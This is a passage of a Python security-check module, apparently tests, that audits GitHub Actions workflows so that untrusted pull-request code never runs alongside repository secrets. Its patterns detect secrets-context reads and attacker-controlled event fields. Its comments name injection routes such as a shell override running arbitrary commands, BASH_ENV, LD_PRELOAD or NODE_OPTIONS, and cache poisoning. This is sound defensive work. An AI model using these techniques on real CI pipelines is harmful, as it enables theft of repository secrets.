"""Untrusted pull-request code must never share a job with repository secrets.

The secret checks parse each workflow with PyYAML (main.yml installs the
version integration-tests/uv.lock pins), since every regex reading of YAML
missed some spelling GitHub accepts. The rest is pattern-based.
"""

import hashlib
import json
import os
import re
import tempfile
import unittest
from unittest import mock
from pathlib import Path
from collections.abc import Callable
from typing import Any

import yaml

REPO = Path(os.environ.get("REPO_ROOT", Path(__file__).resolve().parent.parent))
WORKFLOWS = sorted((REPO / ".github" / "workflows").glob("*.y*ml"))

# Triggers that run with the base repo's secrets and a write-capable context
# while the event payload is attacker-influenced.
def _trigger(events: str) -> re.Pattern[str]:
    """An event under `on:` in block, list-item, scalar or flow-sequence form, at any indent."""
    return re.compile(
        rf"^(?:on|'on'|\"on\"):\s*(?:(?:{events})\b|\[[^\]]*\b(?:{events})\b)"
        rf"|^\s+(?:-\s*)?(?:{events})\s*:?\s*(?:#.*)?$",
        re.M,
    )


_PRIVILEGED_TRIGGER = _trigger("pull_request_target|workflow_run")
# Any index into pull_requests: the runner turns `[ 0 ]`, `['0']`, `['0e0']` and `['']`
# into element 0, and _dotted() has made some of those `.0` already. Matching any
# index or digit-led property is simpler than mirroring its number parsing, and fails closed.
_ANY_INDEX = r"(?:\s*\[[^\]]*\]|\.[\d-][\w-]*)"
# Read after _dotted(): expression property names are case-insensitive. head.repo
# counts too, since checking out that repository on pull_request_target is the fork.
# merge_commit_sha is refs/pull/<n>/merge, and workflow_run carries the head of the
# run that triggered it.
_PR_HEAD_REF = re.compile(
    r"github\.event\.pull_request\.(?:head\.(?:sha|ref|repo)|merge_commit_sha)\b"
    r"|github\.event\.workflow_run\.(?:head_sha|head_branch|head_repository|head_commit"
    rf"|pull_requests{_ANY_INDEX}?\.head\.(?:sha|ref|repo))\b"
    r"|github\.head_ref\b|refs/pull/",
    re.IGNORECASE,
)
# A whole object that holds the head, e.g. toJSON(github.event.pull_request.head).
# Matched inside expressions only, where `github` is always the context.
_HEAD_HOLDING_OBJECT = re.compile(
    r"(?<![\w.])github(?:\.event(?:\.pull_request(?:\.head)?"
    rf"|\.workflow_run(?:\.pull_requests{_ANY_INDEX}?(?:\.head)?)?)?)?(?![\w.\[])",
    re.IGNORECASE,
)


def _dotted(text: str) -> str:
    """Expression property access in one spelling: `x['y']` and `x . y` become `x.y`.

    The expression lexer skips any Unicode whitespace between tokens, newlines included.
    """
    # Grouping parentheses don't change what is read: `(x.head).sha`, `x.head[('sha')]`.
    # They become spaces, so `toJSON(github)` keeps `github` a word of its own.
    text = re.sub(r"[()]", " ", text)
    text = re.sub(r"\[\s*(['\"])([A-Za-z0-9_-]+)\1\s*\]", r".\2", text)
    return re.sub(r"\s*\.\s*", ".", text)


def _strings(value: Any) -> list[str]:
    if isinstance(value, str):
        return [value]
    if isinstance(value, dict):
        return [s for k, v in value.items() for s in _strings(k) + _strings(v)]
    if isinstance(value, list):
        return [s for v in value for s in _strings(v)]
    return []


def _expressions(text: str) -> list[str]:
    """The body of every `${{ }}`, closed the way the runner closes it.

    A `}}` inside a single-quoted string doesn't end the expression (`''` is an
    escaped quote, so each `'` just toggles). An unclosed one runs to the end.
    """
    bodies, start = [], text.find("${{")
    while start != -1:
        i, quoted = start + 3, False
        while i < len(text) and (quoted or not text.startswith("}}", i)):
            quoted ^= text[i] == "'"
            i += 1
        bodies.append(text[start + 3 : i])
        start = text.find("${{", i + 2)
    return bodies


# An index that is only a quoted name or a number. Anything else is computed,
# including the `*` wildcard, which returns every property (sha, ref and repo on head).
_LITERAL_INDEX = re.compile(r"""\[\s*(?:'[A-Za-z0-9_-]*'|"[A-Za-z0-9_-]*"|\d+)\s*\]""")
_WILDCARD_PROPERTY = re.compile(r"\.\s*\*")


def _computes_an_index(text: str) -> bool:
    """An expression indexes with something other than a literal, e.g. `head[true && 'sha']`.

    Patterns can't evaluate expressions, so a privileged workflow fails closed on these.
    """
    return any(
        "[" in _LITERAL_INDEX.sub("", e) or _WILDCARD_PROPERTY.search(e) for e in _expressions(text)
    )


# These can assemble `refs/pull/<n>/merge` from pieces, e.g. format('refs/{0}/{1}/merge',
# 'pull', number), or decode it from an escaped literal, so a privileged workflow fails closed.
_BUILDS_A_STRING = re.compile(r"\b(?:format|join|fromjson)\s*\(", re.IGNORECASE)


def _builds_a_string(text: str) -> bool:
    return any(_BUILDS_A_STRING.search(e) for e in _expressions(text))


def _splices_an_expression(text: str) -> bool:
    """A value that is anything but one whole `${{ }}`, e.g. `refs/${{ 'pull' }}/1/merge`.

    The runner pastes each result into the text around it, and `''`, a null, `&&`, `||`,
    case() or an unmatched hashFiles() can supply or split any piece, so this fails closed.
    """
    bodies = _expressions(text)
    return bool(bodies) and not (len(bodies) == 1 and text.strip() == f"${{{{{bodies[0]}}}}}")


def _reads_a_head_holding_object(text: str) -> bool:
    return any(_HEAD_HOLDING_OBJECT.search(_dotted(e)) for e in _expressions(text))


# Any other field of the pull request or triggering run can name PR code: the title and
# body are the author's text, and a title of refs/pull/<n>/merge is a ref checkout fetches.
_UNSAFE_EVENT_FIELD = re.compile(
    rf"github\.event\.(?:pull_request|workflow_run(?:\.pull_requests{_ANY_INDEX})?)\."
    rf"(?!(?:number|base\.sha|conclusion)(?![\w.\[])|pull_requests{_ANY_INDEX})",
    re.IGNORECASE,
)
# The pull request is not the only part of the payload the author writes. On
# `synchronize` the head and previous head SHAs arrive as `after` and `before`;
# on `edited` the author's previous title and body arrive under `changes`; and
# `workflow.name` is the triggering workflow's own name. Each is a string a
# checkout can be pointed at, and none sits under `pull_request`.
_UNSAFE_TOP_LEVEL_EVENT_FIELD = re.compile(
    r"github\.event\.(?:after|before|changes\.|workflow\.)",
    re.IGNORECASE,
)


def _reads_an_unsafe_event_field(text: str) -> bool:
    return any(
        _UNSAFE_EVENT_FIELD.search(_dotted(e))
        or _UNSAFE_TOP_LEVEL_EVENT_FIELD.search(_dotted(e))
        for e in _expressions(text)
    )


# A downstream copy of this repository signs off its own privileged workflows in an optional
# .github/workflow-trust-pins.json, so this file stays the same in every copy:
#   {"privileged": {"<file>.yml": "<sha256>"}, "pr_data_readers": {"<file>.yml": "<sha256>"},
#    "reviewed_scripts": {"<file>.yml: <step name>": "<sha256 of the run body>"},
#    "reviewed_env_names": ["<NAME>", ...]}
# Every entry takes the same security sign-off as the pins below. A malformed file fails the checks.
EXTRA_PINS_FILE = REPO / ".github" / "workflow-trust-pins.json"


def _extra_pins(path: Path, kind: str) -> dict[str, str]:
    if not path.is_file():
        return {}
    data = json.loads(path.read_text(encoding="utf-8"))
    pins = data.get(kind, {}) if isinstance(data, dict) else None
    if not isinstance(pins, dict) or not all(
        isinstance(k, str) and isinstance(v, str) and re.fullmatch(r"[0-9a-f]{64}", v) for k, v in pins.items()
    ):
        raise ValueError(f"{path.name}: '{kind}' must map workflow file names to SHA-256 digests")
    return dict(pins)



def _extra_names(path: Path) -> frozenset[str]:
    """The `reviewed_env_names` of the optional pins file."""
    if not path.is_file():
        return frozenset()
    data = json.loads(path.read_text(encoding="utf-8"))
    names = data.get("reviewed_env_names", []) if isinstance(data, dict) else None
    if not isinstance(names, list) or not all(
        isinstance(n, str) and re.fullmatch(r"[A-Z_][A-Z0-9_]*", n) for n in names
    ):
        raise ValueError(f"{path.name}: 'reviewed_env_names' must list upper-case variable names")
    return frozenset(names)


# A shell or github-script body can fetch PR code from the event file or a ref it builds,
# which no pattern can rule out, so a privileged workflow runs only bodies a security
# reviewer has read. Add a body's SHA-256 with the same sign-off as the allowlist below.
REVIEWED_SCRIPTS = {
    "45147d6fb514b6317be982e53ec609df75a8e9d9819266d5c7d0582278db3e44": "post-release-probe.yml: Check the probe is configured",
    "702b7387f6463ee3bf250f858beb60c0b79bf2a69e9b40b09712afc18ac63fc9": "post-release-probe.yml: Probe",
    "5ecb769ad73c21cabf679e16e9789e26703180160bf1f99c256550d611d66a27": "post-release-probe.yml: Open or update an alert issue",
    "8ea3df04f08a086a5bd673a77689303e2ebeca9cec5674345406b568089dcdd8": "post-release-probe.yml: Close the alert once healthy again",
    "0df893cfbecb5f8cf7dc7516c1a45f00ef89eacacf9753b3890673d5c0a8b69d": "dco.yml: Check Signed-off-by on every commit",
    **{digest: label for label, digest in _extra_pins(EXTRA_PINS_FILE, "reviewed_scripts").items()},
}


# A `shell:` is the program the reviewed body is handed to, so overriding it runs
# code the hash never covers — `bash -c '<anything>; bash {0}'` leaves every
# reviewed body in place. Only GitHub's own shells keep the hash meaningful.
_BUILT_IN_SHELLS = frozenset(
    {"bash", "sh", "pwsh", "powershell", "python", "cmd"}
)


def _shells(value: Any) -> list[str]:
    """Every `shell:` value, including `defaults.run.shell`."""
    if isinstance(value, dict):
        found = [v for k, v in value.items() if k == "shell" and isinstance(v, str)]
        return found + [t for v in value.values() for t in _shells(v)]
    if isinstance(value, list):
        return [t for v in value for t in _shells(v)]
    return []


def _overridden_shells(workflow: Any) -> list[str]:
    """Any `shell:` that is not one of GitHub's built-ins."""
    return [t for t in _shells(workflow) if t.strip().lower() not in _BUILT_IN_SHELLS]


def _uses(value: Any) -> list[str]:
    """Every `uses:` value: step actions and reusable-workflow calls alike."""
    if isinstance(value, dict):
        found = [v for k, v in value.items() if k == "uses" and isinstance(v, str)]
        return found + [u for v in value.values() for u in _uses(v)]
    if isinstance(value, list):
        return [u for v in value for u in _uses(v)]
    return []


# What a `uses:` may name in a privileged workflow. The body of an action is not
# hashed here, so swapping the action runs unreviewed code while every reviewed
# `script` stays byte for byte the same.
# Pinned by commit SHA, never by tag: a tag can be moved onto other code without
# this file changing. Add one with the same sign-off as REVIEWED_SCRIPTS.
REVIEWED_USES = {
    "actions/checkout@11d5960a326750d5838078e36cf38b85af677262",
    "actions/github-script@f28e40c7f34bde8b3046d885e986cb6290c5673b",
}


def _unreviewed_uses(workflow: Any) -> list[str]:
    """Every `uses:` that is not an allowlisted pin. A trailing ` # v4` comment is
    not part of the value. A local reusable workflow (`./.github/workflows/x.yml`)
    never matches on purpose: its own steps are not scanned here, and
    `secrets: inherit` would hand it the caller's secrets."""
    return [
        u for u in _uses(workflow)
        if u.split("#", 1)[0].strip() not in REVIEWED_USES
    ]


# The rest of a privileged workflow fails closed too: reviewed bodies and pinned
# actions mean nothing once a key runs them somewhere else. `container:` is the
# shell every built-in `bash` really is, `services:` start images beside it,
# `runs-on: self-hosted` hands the job to a machine this file cannot see, and
# checkout's `repository`/`ref` swap the tree a reviewed body runs from. So every
# key a privileged workflow, job or step sets must be one listed here, with the
# same sign-off as REVIEWED_SCRIPTS.
_REVIEWED_WORKFLOW_KEYS = frozenset(
    {"name", "run-name", "on", True, "permissions", "concurrency", "env", "defaults", "jobs"}
)
_REVIEWED_JOB_KEYS = frozenset(
    {"name", "runs-on", "permissions", "if", "needs", "steps", "timeout-minutes",
     "concurrency", "outputs", "env", "defaults", "continue-on-error", "environment"}
)
_REVIEWED_STEP_KEYS = frozenset(
    {"name", "id", "if", "run", "shell", "uses", "with", "env", "timeout-minutes",
     "continue-on-error", "working-directory"}
)
_REVIEWED_DEFAULTS_RUN_KEYS = frozenset({"shell", "working-directory"})
# GitHub-hosted images only, by the exact labels in the runner-images README table
# (https://github.com/actions/runner-images#available-images). A self-hosted runner can
# register any other string, `ubuntu-22.04-selfhosted` or `ubuntu-24.04-large` alike, so a
# label GitHub adds later fails here until it is listed.
_GITHUB_HOSTED_RUNNERS = frozenset({
    "ubuntu-latest", "ubuntu-slim",
    "ubuntu-26.04", "ubuntu-24.04", "ubuntu-22.04",
    "ubuntu-26.04-arm", "ubuntu-24.04-arm", "ubuntu-22.04-arm",
    "windows-latest", "windows-2025", "windows-2025-vs2026", "windows-2022",
    "windows-11-arm", "windows-11-vs2026-arm",
    "macos-latest", "macos-26", "macos-15", "macos-14",
    "macos-26-xlarge", "macos-15-xlarge", "macos-14-xlarge",
    "macos-latest-large", "macos-26-large", "macos-15-large", "macos-14-large",
    "macos-26-intel", "macos-15-intel",
})

# The inputs each reviewed action may be given. Absent from checkout: `repository`,
# `ref`, `token`, `ssh-key` and `submodules`, which pick the code a reviewed body
# then runs; without them it checks out the commit the event names on the base
# repository.
REVIEWED_INPUTS = {
    "actions/checkout@11d5960a326750d5838078e36cf38b85af677262": frozenset(
        {"fetch-depth", "fetch-tags", "persist-credentials", "sparse-checkout",
         "sparse-checkout-cone-mode", "show-progress", "clean"}
    ),
    "actions/github-script@f28e40c7f34bde8b3046d885e986cb6290c5673b": frozenset(
        {"script", "github-token", "result-encoding", "retries"}
    ),
}

# Environment variable names a privileged workflow may set. A name is what the
# program reads, so `BASH_ENV`, `LD_PRELOAD` or `NODE_OPTIONS` run other code
# under a reviewed body; listing what is allowed fails closed on every such name.
REVIEWED_ENV_NAMES = frozenset(
    {"PROBE_URL", "PROBE_TOKEN", "PROBE_SUMMARY",
     "NUMBER", "BASE", "REPO", "GH_TOKEN", "UPSTREAM"}
) | _extra_names(EXTRA_PINS_FILE)


def _unreviewed_env(where: str, env: Any) -> list[str]:
    if env is None:
        return []
    if not isinstance(env, dict):
        return [f"{where}: env that is not a mapping"]
    return [f"{where}: env {name!r}" for name in env if name not in REVIEWED_ENV_NAMES]


def _unreviewed_defaults(where: str, defaults: Any) -> list[str]:
    if defaults is None:
        return []
    if not isinstance(defaults, dict) or set(defaults) - {"run"}:
        return [f"{where}: defaults other than run"]
    run = defaults.get("run")
    if not isinstance(run, dict):
        return [f"{where}: defaults.run that is not a mapping"]
    return [f"{where}: defaults.run.{k}" for k in run if k not in _REVIEWED_DEFAULTS_RUN_KEYS]


def _action_identity(uses: str) -> str:
    """A `uses:` as the runner resolves it: no trailing comment, owner/repo/path without case or empty and `.`
    segments, so `Actions/GitHub-Script/@<sha>` is the reviewed `actions/github-script@<sha>`."""
    path, _, ref = uses.split("#", 1)[0].strip().partition("@")
    return "/".join(seg for seg in path.lower().split("/") if seg not in ("", ".")) + "@" + ref


def _unreviewed_step(where: str, step: Any, merge_time: bool = False) -> list[str]:
    if not isinstance(step, dict):
        return [f"{where}: a step that is not a mapping"]
    found = [f"{where}: {k}" for k in step if k not in _REVIEWED_STEP_KEYS]
    found += _unreviewed_env(where, step.get("env"))
    uses = step.get("uses")
    if isinstance(uses, str):
        allowed = REVIEWED_INPUTS.get(_action_identity(uses))
        inputs = step.get("with") or {}
        if not isinstance(inputs, dict):
            found.append(f"{where}: with that is not a mapping")
        elif allowed is not None:
            name = uses.split("@", 1)[0]
            if merge_time and name.lower() == "actions/checkout":
                # The merge-time exemption's own checkout allowance (_BASE_TREE_CHECKOUT_INPUTS), matched without case.
                found += [f"{where}: {name} input {k!r}" for k in inputs
                          if not (isinstance(k, str) and k.lower() in _BASE_TREE_CHECKOUT_INPUTS)]
            else:
                found += [f"{where}: {name} input {k!r}" for k in inputs if k not in allowed]
    return found


def _unreviewed_parts(workflow: Any, merge_time: bool = False) -> list[str]:
    """Each key, runner, input or env name in a privileged workflow that is not reviewed. `merge_time` applies the
    merge-time exemption's checkout allowance, so the structural check and the exemption agree."""
    if not isinstance(workflow, dict):
        return ["the workflow is not a mapping"]
    found = [f"workflow: {k}" for k in workflow if k not in _REVIEWED_WORKFLOW_KEYS]
    found += _unreviewed_env("workflow", workflow.get("env"))
    found += _unreviewed_defaults("workflow", workflow.get("defaults"))
    jobs = workflow.get("jobs")
    if jobs is None:
        return found
    if not isinstance(jobs, dict):
        return found + ["jobs is not a mapping"]
    for job_id, job in jobs.items():
        where = f"job {job_id}"
        if not isinstance(job, dict):
            found.append(f"{where}: not a mapping")
            continue
        found += [f"{where}: {k}" for k in job if k not in _REVIEWED_JOB_KEYS]
        runs_on = job.get("runs-on")
        if runs_on is not None and not (isinstance(runs_on, str) and runs_on in _GITHUB_HOSTED_RUNNERS):
            found.append(f"{where}: runs-on {runs_on!r}")
        found += _unreviewed_env(where, job.get("env"))
        found += _unreviewed_defaults(where, job.get("defaults"))
        steps = job.get("steps") or []
        if not isinstance(steps, list):
            found.append(f"{where}: steps is not a list")
            continue
        for i, step in enumerate(steps):
            found += _unreviewed_step(f"{where} step {i + 1}", step, merge_time)
    return found


def _scripts(value: Any) -> list[str]:
    """Every `run` and `script` string: step commands and actions/github-script bodies. The runner reads action inputs
    without case (`Script:` is github-script's body), so a key counts in any case."""
    if isinstance(value, dict):
        found = [
            v for k, v in value.items()
            if isinstance(k, str) and k.casefold() in ("run", "script") and isinstance(v, str)
        ]
        return found + [s for v in value.values() for s in _scripts(v)]
    if isinstance(value, list):
        return [s for v in value for s in _scripts(v)]
    return []


def _unreviewed_scripts(workflow: Any) -> list[str]:
    """The SHA-256 of each script body missing from REVIEWED_SCRIPTS."""
    hashes = [hashlib.sha256(s.encode("utf-8")).hexdigest() for s in _scripts(workflow)]
    return [h for h in hashes if h not in REVIEWED_SCRIPTS]


def _conditions(value: Any) -> list[str]:
    """Every `if:` value as an expression; a job or step condition needs no `${{ }}`."""
    if isinstance(value, dict):
        found = [
            v if v.lstrip().startswith("${{") else f"${{{{ {v} }}}}"
            for k, v in value.items()
            if k == "if" and isinstance(v, str)
        ]
        return found + [c for v in value.values() for c in _conditions(v)]
    if isinstance(value, list):
        return [c for v in value for c in _conditions(v)]
    return []


def _references_pr_head(text: str) -> bool:
    """The raw file or any parsed YAML string (quotes and folds resolved) reads the PR head."""
    if _PR_HEAD_REF.search(_dotted(text)) or _reads_a_head_holding_object(text):
        return True
    try:
        workflow = yaml.load(text, Loader=_StrictLoader)
    except yaml.YAMLError:
        return True
    strings = _strings(workflow) + _conditions(workflow)
    if _overridden_shells(workflow) or _unreviewed_uses(workflow) or _unreviewed_parts(workflow):
        return True
    return (
        bool(_unreviewed_scripts(workflow))
        or _reads_the_head_in(strings)
        or any(_reads_an_unsafe_event_field(s) for s in strings)
    )


def _reads_the_head_in(strings: list[str]) -> bool:
    """A parsed string or condition that names the PR head, or builds, splices or indexes a value this can't read."""
    return any(
        _PR_HEAD_REF.search(_dotted(s))
        or _computes_an_index(s)
        or _builds_a_string(s)
        or _splices_an_expression(s)
        or _reads_a_head_holding_object(s)
        for s in strings
    )


# Any use of the secrets context except GITHUB_TOKEN: dot or index access, any case
# (secret names are case-insensitive), and whole-context uses such as toJSON(secrets).
# String literals are skipped whole, so a `}` or the word "secrets" inside quotes
# neither ends the expression early nor counts as a read.
_SECRET = re.compile(
    r"\$\{\{(?:'[^']*'|[^}'])*?\bsecrets\b(?!\s*(?:\.\s*GITHUB_TOKEN\b|\[\s*['\"]GITHUB_TOKEN['\"]\s*\]))",
    re.IGNORECASE,
)

# A workflow listed here may keep a privileged trigger; it must never check out
# PR code. Add to it only with a security reviewer's sign-off. post-release-probe
# runs on the release workflow (tag pushes only) and checks out the default branch.
PRIVILEGED_TRIGGER_ALLOWLIST = {"post-release-probe.yml"}

# A privileged workflow signed off by its content, not its name: the SHA-256 of
# the file's raw bytes, as `sha256sum .github/workflows/<name>` prints it. Any
# edit, or another file of the same name, fails until a security reviewer reads
# it and pins the new hash. A pinned file that is not in the tree has nothing to
# check. dco.yml is a sign-off check: it reads a pull request's commits through
# the API and fetches or checks out nothing of it.
PINNED_PRIVILEGED_WORKFLOWS = {
    "dco.yml": "4d2ad49edd32c642d57e6e997fa5cb6d1cf3ee7f59a46b3b609b7d6102169310",
    **_extra_pins(EXTRA_PINS_FILE, "privileged"),
}

# Reusable workflows that a pinned privileged caller may call although they check out the PR: each reads the PR as
# data only (every command is the base branch's own script, the PR is never on a path or imported, the token is
# read-only, no secret is read and no checkout keeps credentials). Pinned by the SHA-256 of the file's raw bytes, so
# any edit fails until a security reviewer reads it and pins the new hash.
PINNED_PR_DATA_READERS: dict[str, str] = _extra_pins(EXTRA_PINS_FILE, "pr_data_readers")

_FORK_GUARDS = {
    "github.event.pull_request.head.repo.full_name == github.repository",
    "github.repository == github.event.pull_request.head.repo.full_name",
}
# The events that run from the pull request merge commit and give a same-repo
# head the repository's secrets. A fork is handed none of them, so what these
# checks guard is the self-hosted runner and the intent: secrets only for a
# head in this repository. `issue_comment` is not one of them — it runs the
# workflow file from the default branch, so a pull request cannot change what
# runs or what it is given.
UNTRUSTED_PULL_REQUEST_EVENTS = frozenset({
    "pull_request",
    "pull_request_review",
    "pull_request_review_comment",
})

_EVENT_IS = re.compile(r"^github\.event_name == '([^']*)'$")
_EVENT_IS_NOT = re.compile(r"^github\.event_name != '([^']*)'$")


def _excludes_untrusted(term: str, untrusted: frozenset[str]) -> bool:
    """Whether this conjunct is false for every untrusted event in ``untrusted``.

    Naming one event rules out the rest, so `== 'issue_comment'` excludes them
    all and `== 'pull_request_review'` excludes none of them once that event
    counts. Ruling one out says nothing about the others, so `!=` only helps
    when it is the only untrusted event the workflow is triggered by.
    """
    equals = _EVENT_IS.match(term)
    if equals is not None:
        return equals.group(1) not in untrusted
    not_equals = _EVENT_IS_NOT.match(term)
    return not_equals is not None and untrusted <= {not_equals.group(1)}


def _text(path: Path) -> str:
    return path.read_text(encoding="utf-8")


def _parsed(path: Path) -> Any:
    try:
        return yaml.load(_text(path), Loader=_StrictLoader)
    except yaml.YAMLError:
        return None


def _unsigned_privileged_workflows(
    paths: list[Path],
    allowlist: set[str] = PRIVILEGED_TRIGGER_ALLOWLIST,
    pinned: dict[str, str] = PINNED_PRIVILEGED_WORKFLOWS,
) -> list[str]:
    """Each privileged workflow that is neither allowlisted by name nor the exact file pinned."""
    offenders = []
    for p in paths:
        if not _privileged(_text(p)) or p.name in allowlist:
            continue
        actual = hashlib.sha256(p.read_bytes()).hexdigest()
        if p.name not in pinned:
            offenders.append(f"{p.name}: privileged trigger with no security sign-off")
        elif actual != pinned[p.name]:
            offenders.append(
                f"{p.name}: changed since its security sign-off (pinned {pinned[p.name]}, now {actual}); "
                "a security reviewer must read it and pin the new hash"
            )
    return offenders


# The keys a job calling a PR-data reader may have. `secrets` (even `inherit`), `with` (inputs could carry an event
# field such as the head SHA into the reader) and `runs-on`/`steps` are refused, and `permissions` is required: job
# permissions are the ceiling the callee can only lower, and an omitted block would hand it the default token.
# `cache-mode` is required too, as `read` or `none`: with no explicit mode on the calling job the callee may declare
# `write` and poison the default-branch cache that trusted `push` runs restore. A job value overrides a workflow-level
# one, so only the job's own value counts.
_DATA_READER_CALL_KEYS = frozenset({"name", "uses", "permissions", "cache-mode", "concurrency"})
_READ_ONLY_CACHE_MODES = frozenset({"read", "none"})


def _read_only(permissions: Any) -> bool:
    """A permissions block that is present and grants no write: `{}`, `read-all`, or scopes set to read or none."""
    if permissions == "read-all":
        return True
    return isinstance(permissions, dict) and all(v in ("read", "none") for v in permissions.values())


def _calls_only_pinned_data_readers(
    path: Path,
    pinned: dict[str, str] | None = None,
    readers: dict[str, str] | None = None,
) -> bool:
    """A pinned privileged caller whose every job only calls a pinned PR-data reader in this repository, by hash."""
    pinned = PINNED_PRIVILEGED_WORKFLOWS if pinned is None else pinned
    readers = PINNED_PR_DATA_READERS if readers is None else readers
    if pinned.get(path.name) != hashlib.sha256(path.read_bytes()).hexdigest():
        return False
    if _SECRET.search(_text(path)):
        return False  # the caller hands the callee nothing but GITHUB_TOKEN
    workflow = _parsed(path)
    jobs = workflow.get("jobs") if isinstance(workflow, dict) else None
    if not isinstance(jobs, dict) or not jobs:
        return False
    prefix = "./.github/workflows/"
    for job in jobs.values():
        if not isinstance(job, dict) or set(job) - _DATA_READER_CALL_KEYS or not _read_only(job.get("permissions")):
            return False
        cache_mode = job.get("cache-mode")
        if not isinstance(cache_mode, str) or cache_mode not in _READ_ONLY_CACHE_MODES:
            return False
        uses = job.get("uses")
        if not isinstance(uses, str) or not uses.startswith(prefix) or "@" in uses:
            return False
        name = uses[len(prefix):]
        called = path.parent / name
        if called.name != name or name not in readers or not called.is_file():
            return False
        if hashlib.sha256(called.read_bytes()).hexdigest() != readers[name]:
            return False
    return True


# A pinned privileged workflow that acts only on a pull request that has already merged, such as a backport. By then
# every commit of the pull request is on the base branch, merged through its ruleset, so there is no unreviewed
# pull-request code left to run; and pull_request_target runs the base branch's own workflow file. What stays
# attacker-influenced is payload text (title, body, labels), which the file's content pin puts in front of a security
# reviewer. Each of these must still hold, or the workflow gets the full reviewed-scripts check: only
# pull_request_target, only `closed` and `labeled`; every job's `if` has `merged == true` as a top-level `&&` term of
# every `||` branch; nothing that names the head, read raw or parsed, and nothing the parsed-string detectors of the
# full check fail closed on; only the pull-request fields in _MERGE_TIME_PR_FIELDS; no event file; every run and script
# body in REVIEWED_SCRIPTS (a shell can fetch the head from the event file or a ref it builds, which no pattern rules
# out); only reviewed keys and env names, GitHub-hosted runners and built-in shells; every action pinned by commit; and
# checkouts given only inputs that keep the base repository's own commit. Payload text (title, body, labels) and
# unlisted pinned actions are what the exemption waives.
_MERGED_GUARD = "github.event.pull_request.merged == true"
_MERGE_TIME_TYPES = frozenset({"closed", "labeled"})
# An allowlist, not a denylist: `repository`, `ref`, `ssh-key`, `submodules` and `github-server-url` (the host it
# clones from, and sends the token to) each pick another tree, and a later checkout release can add more.
_BASE_TREE_CHECKOUT_INPUTS = REVIEWED_INPUTS["actions/checkout@11d5960a326750d5838078e36cf38b85af677262"] | {"token"}
# Owner, repo and an optional path, each segment a name, so no empty, `.` or `..` segment can make one action look like
# another; then a commit SHA.
_PINNED_ACTION = re.compile(r"(?:(?!\.+[/@])[\w.-]+/)+(?!\.+@)[\w.-]+@[0-9a-f]{40}")
# The pull-request fields an exempt workflow may read: payload text and the base side. An allowlist, because the head
# has more names than `_PR_HEAD_REF` lists: `head.label` is `owner:branch`, `patch_url`, `diff_url` and `commits_url`
# serve the head's code, and `statuses_url` and `_links` carry the head SHA.
_MERGE_TIME_PR_FIELDS = frozenset({
    "number", "title", "body", "merged", "merged_at", "merged_by", "state", "draft", "html_url", "labels", "base",
    "user", "author_association", "created_at", "updated_at", "closed_at",
})
_PR_FIELD = re.compile(r"github\.event\.pull_request\.([\w-]*)", re.IGNORECASE)
# The event payload as a file (`$GITHUB_EVENT_PATH`, `${{ github.event_path }}`) holds the head as well.
_EVENT_FILE = re.compile(r"github[._]event[._]path", re.IGNORECASE)


def _admits_unmerged_pull_requests(expr: str) -> bool:
    """Fail closed: every top-level `||` branch must carry `merged == true` as a top-level `&&` term."""
    for raw_branch in _split_top_level(_strip_outer_parens(expr), "||"):
        branch = _strip_outer_parens(raw_branch)
        if len(_split_top_level(branch, "||")) > 1:
            if _admits_unmerged_pull_requests(branch):
                return True
            continue
        if _MERGED_GUARD not in (_strip_outer_parens(t) for t in _split_top_level(branch, "&&")):
            return True
    return False


def _runs_only_on_merged_pull_requests(path: Path, pinned: dict[str, str] | None = None) -> bool:
    """A pinned pull_request_target workflow whose every job runs only on a merged pull request, from the base tree."""
    pinned = PINNED_PRIVILEGED_WORKFLOWS if pinned is None else pinned
    if pinned.get(path.name) != hashlib.sha256(path.read_bytes()).hexdigest():
        return False
    text = _text(path)
    if _PR_HEAD_REF.search(_dotted(text)) or _reads_a_head_holding_object(text):
        return False
    workflow = _parsed(path)
    if not isinstance(workflow, dict) or _unreviewed_parts(workflow, merge_time=True) or _overridden_shells(workflow):
        return False
    strings = _strings(workflow) + _conditions(workflow)
    if _reads_the_head_in(strings) or any(_EVENT_FILE.search(_dotted(s)) for s in strings):
        return False
    fields = {f.lower() for s in strings for e in _expressions(s) for f in _PR_FIELD.findall(_dotted(e))}
    if fields - _MERGE_TIME_PR_FIELDS:
        return False
    if _unreviewed_scripts(workflow):
        return False
    on = workflow.get("on", workflow.get(True))
    trigger = on.get("pull_request_target") if isinstance(on, dict) and set(on) == {"pull_request_target"} else None
    types = trigger.get("types") if isinstance(trigger, dict) else None
    if not isinstance(types, list) or not types or not set(types) <= _MERGE_TIME_TYPES:
        return False
    jobs = workflow.get("jobs")
    if not isinstance(jobs, dict) or not jobs:
        return False
    for job in jobs.values():
        if not isinstance(job.get("runs-on"), str) or job["runs-on"] not in _GITHUB_HOSTED_RUNNERS:
            return False
        condition = job.get("if")
        if not isinstance(condition, str) or _admits_unmerged_pull_requests(_normalize_condition(condition)):
            return False
        steps = job.get("steps")
        if not isinstance(steps, list):
            return False
        for step in steps:
            uses = step.get("uses")
            if uses is None:
                continue
            if not isinstance(uses, str) or not _PINNED_ACTION.fullmatch(uses.strip()):
                return False
            inputs = step.get("with") or {}
            if not isinstance(inputs, dict):
                return False
            # The runner matches the action's owner/repo and its input names case-insensitively. Any action in the
            # checkout repository counts as a checkout.
            if _action_identity(uses).split("@", 1)[0].split("/")[:2] == ["actions", "checkout"] and not all(
                isinstance(k, str) and k.lower() in _BASE_TREE_CHECKOUT_INPUTS for k in inputs
            ):
                return False
    return True


def _split_top_level(expr: str, op: str) -> list[str]:
    parts, depth, quoted, start, i = [], 0, False, 0, 0
    while i < len(expr):
        ch = expr[i]
        if ch == "'":
            quoted = not quoted
        elif not quoted and ch == "(":
            depth += 1
        elif not quoted and ch == ")":
            depth -= 1
        elif not quoted and depth == 0 and expr.startswith(op, i):
            parts.append(expr[start:i].strip())
            start = i + len(op)
            i = start
            continue
        i += 1
    parts.append(expr[start:].strip())
    return parts


def _strip_outer_parens(expr: str) -> str:
    # The same quote rule as _split_top_level (`''` toggles twice): a `(` or `)` inside a string literal is text, or
    # `(guard && '(') || (true && ')')` would lose its outer parentheses and hide the top-level `||` from the split.
    while expr.startswith("(") and expr.endswith(")"):
        depth, quoted = 0, False
        for i, ch in enumerate(expr):
            if ch == "'":
                quoted = not quoted
            elif not quoted:
                depth += ch == "("
                depth -= ch == ")"
            if depth == 0 and i < len(expr) - 1:
                return expr
        expr = expr[1:-1].strip()
    return expr


def _normalize_condition(raw: str) -> str:
    lines = [re.sub(r"\s+#[^']*$", "", line) for line in raw.splitlines()]
    expr = " ".join(lines).strip()
    expr = re.sub(r"^[>|][-+]?", "", expr).strip()
